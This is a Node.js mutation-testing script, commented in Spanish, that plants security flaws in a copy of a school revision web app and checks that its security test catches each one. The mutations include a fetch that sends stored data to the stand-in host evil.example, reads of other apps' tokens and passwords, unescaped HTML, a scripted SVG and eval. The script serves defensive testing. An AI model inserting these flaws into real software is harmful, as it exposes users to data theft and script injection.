#!/usr/bin/env node
/*
 * ¿La prueba de seguridad detecta los fallos de verdad?
 *
 *   cd pruebas && node mutaciones.mjs
 *
 * Hace una copia de la web, deshace a propósito una corrección de seguridad (o mete un fallo típico),
 * lanza seguridad.mjs sobre esa copia y exige que FALLE y que lo haga en la comprobación esperada.
 * Si alguna mutación pasa sin que la prueba se queje, la prueba no sirve y este script sale con error.
 * Para lanzar solo algunas: node mutaciones.mjs apodo marcos
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const AQUI = path.dirname(fileURLToPath(import.meta.url));
const ORIGEN = path.resolve(AQUI, '..');

function copiar(destino) {
  fs.cpSync(ORIGEN, destino, { recursive: true, filter: f => !/[\\/](\.git|node_modules|pruebas)([\\/]|$)/.test(path.relative(ORIGEN, f) ? '/' + path.relative(ORIGEN, f) : '') });
}
function cambiar(dir, rel, de, a) {
  const ruta = path.join(dir, rel);
  const t = fs.readFileSync(ruta, 'utf8');
  if (!(de instanceof RegExp ? de.test(t) : t.includes(de))) throw new Error('La mutación no encuentra el texto en ' + rel + ': ' + de);
  fs.writeFileSync(ruta, t.replace(de, a));
}

// Cada mutación: qué fallo mete y qué texto debe aparecer en la comprobación que falla.
const MUTACIONES = [
  ['Quitar la política de seguridad (CSP)', d => cambiar(d, 'index.html', /\s*<meta http-equiv="Content-Security-Policy"[^>]*>/, ''), 'política de seguridad (CSP)'],
  ['Permitir scripts en línea en la CSP', d => cambiar(d, 'index.html', "script-src 'self'", "script-src 'self' 'unsafe-inline'"), 'script-src'],
  ['Volver a cargar Google Fonts', d => cambiar(d, 'index.html', '<link rel="stylesheet" href="css/fuentes.css?v=2">',
    '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Nunito&display=swap">'), 'otras webs'],
  ['La app lee el token de Habitica de la app Hábitos', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';",
    "var CLAVE = 'repasoCole.v1'; try { window.__x = localStorage.getItem('habitos_v1_hab'); } catch (e) {}"), 'no toca el almacenamiento de otras apps'],
  ['La app lee la contraseña de Vacaciones como propiedad', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';",
    "var CLAVE = 'repasoCole.v1'; try { window.__x = localStorage.vacaciones_v1_clave; } catch (e) {}"), 'no toca el almacenamiento de otras apps'],
  ['La app recorre todas las claves del almacenamiento', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';",
    "var CLAVE = 'repasoCole.v1'; try { window.__x = Object.keys(localStorage); } catch (e) {}"), 'no toca el almacenamiento de otras apps'],
  ['La app envía datos a otra web', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';",
    "var CLAVE = 'repasoCole.v1'; try { fetch('https://evil.example/x?t=' + encodeURIComponent(localStorage.getItem('repasoCole.v1'))).catch(function () {}); } catch (e) {}"), 'otras webs'],
  ['Quitar la limpieza de los datos guardados', d => cambiar(d, 'js/app.js', 'return limpiarDatos(JSON.parse(localStorage.getItem(CLAVE) || \'null\'));',
    "var g = JSON.parse(localStorage.getItem(CLAVE) || 'null'); if (g && g.perfiles) { g.progreso = g.progreso || {}; g.historial = g.historial || {}; g.vista = g.vista || {}; g.perfiles.forEach(function (p) { g.progreso[p.id] = g.progreso[p.id] || {}; g.historial[p.id] = g.historial[p.id] || []; }); return g; }"),
    'No se ejecuta el código metido en los datos guardados'],
  ['Dejar de escapar el apodo', d => cambiar(d, 'js/app.js', "'<div class=\"perfil__nombre\">' + esc(p.apodo) + '</div>'", "'<div class=\"perfil__nombre\">' + p.apodo + '</div>'"),
    'No aparece HTML inyectado'],
  ['Dejar de escapar el emoji del índice', d => cambiar(d, 'js/app.js', "'<span class=\"asignatura__emoji\">' + esc(a.emoji) + '</span>'", "'<span class=\"asignatura__emoji\">' + a.emoji + '</span>'"),
    'Un índice o un tema con código no lo ejecuta'],
  ['Dejar de escapar el texto de los apuntes', d => cambiar(d, 'js/formato.js', 'return escapar(t)\n      .replace(/\\*\\*', 'return String(t)\n      .replace(/\\*\\*'),
    'Un índice o un tema con código no lo ejecuta'],
  ['Permitir imágenes de otras webs en los apuntes', d => cambiar(d, 'js/formato.js', 'if (imagenValida(img[2])) {', 'if (true) {'), 'imágenes de otras webs'],
  ['Quitar la protección contra marcos', d => cambiar(d, 'js/seguridad.js', /\(function \(\) \{[\s\S]*\}\)\(\);/, '/* sin protección */'), 'Dentro de otra web'],
  ['Añadir un SVG con código', d => fs.writeFileSync(path.join(d, 'img/trampa.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), 'SVG'],
  ['Dejar un token escrito en el código', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';",
    "var CLAVE = 'repasoCole.v1'; var apiToken = '" + ['0f8e2a6c', '1b3d', '4e5f', '8a9b', '0c1d2e3f4a5b'].join('-') + "';"), 'Ningún token'],
  ['Usar style="" en el HTML (rompería la app con la CSP)', d => cambiar(d, 'js/app.js', "data-estilo=\"margin-top:6px\"", 'style="margin-top:6px"'), 'style'],
  ['Usar eval', d => cambiar(d, 'js/app.js', "var CLAVE = 'repasoCole.v1';", "var CLAVE = 'repasoCole.v1'; eval('1');"), 'eval']
];

// Opcional: node mutaciones.mjs apodo marcos  → solo las mutaciones cuyo nombre contenga esas palabras.
const filtros = process.argv.slice(2).map(x => x.toLowerCase());
const elegidas = MUTACIONES.filter(([n]) => !filtros.length || filtros.some(f => n.toLowerCase().includes(f)));
let malas = 0;
console.log('Comprobando que la prueba de seguridad detecta ' + elegidas.length + ' fallos metidos a propósito…\n');
for (const [nombre, aplicar, esperado] of elegidas) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'repaso-mutacion-'));
  try {
    copiar(dir);
    aplicar(dir);
    const r = spawnSync(process.execPath, [path.join(AQUI, 'seguridad.mjs')], { env: { ...process.env, RAIZ: dir }, encoding: 'utf8', timeout: 240000 });
    const fallidas = (r.stdout || '').split('\n').filter(l => l.includes('❌'));
    const detectada = r.status === 1 && fallidas.some(l => l.includes(esperado));
    if (detectada) console.log('  ✅ Detectado: ' + nombre + '\n       ' + fallidas.filter(l => l.includes(esperado))[0].trim());
    else { malas++; console.log('  ❌ NO detectado: ' + nombre + ' (salida ' + r.status + ')\n       ' + (fallidas.join('\n       ') || (r.stderr || '').slice(0, 400))); }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
console.log('\n' + (malas ? '❌ ' + malas + ' fallo(s) no detectado(s): hay que mejorar la prueba.' : '✅ La prueba detecta todos los fallos metidos a propósito.'));
process.exit(malas ? 1 : 0);
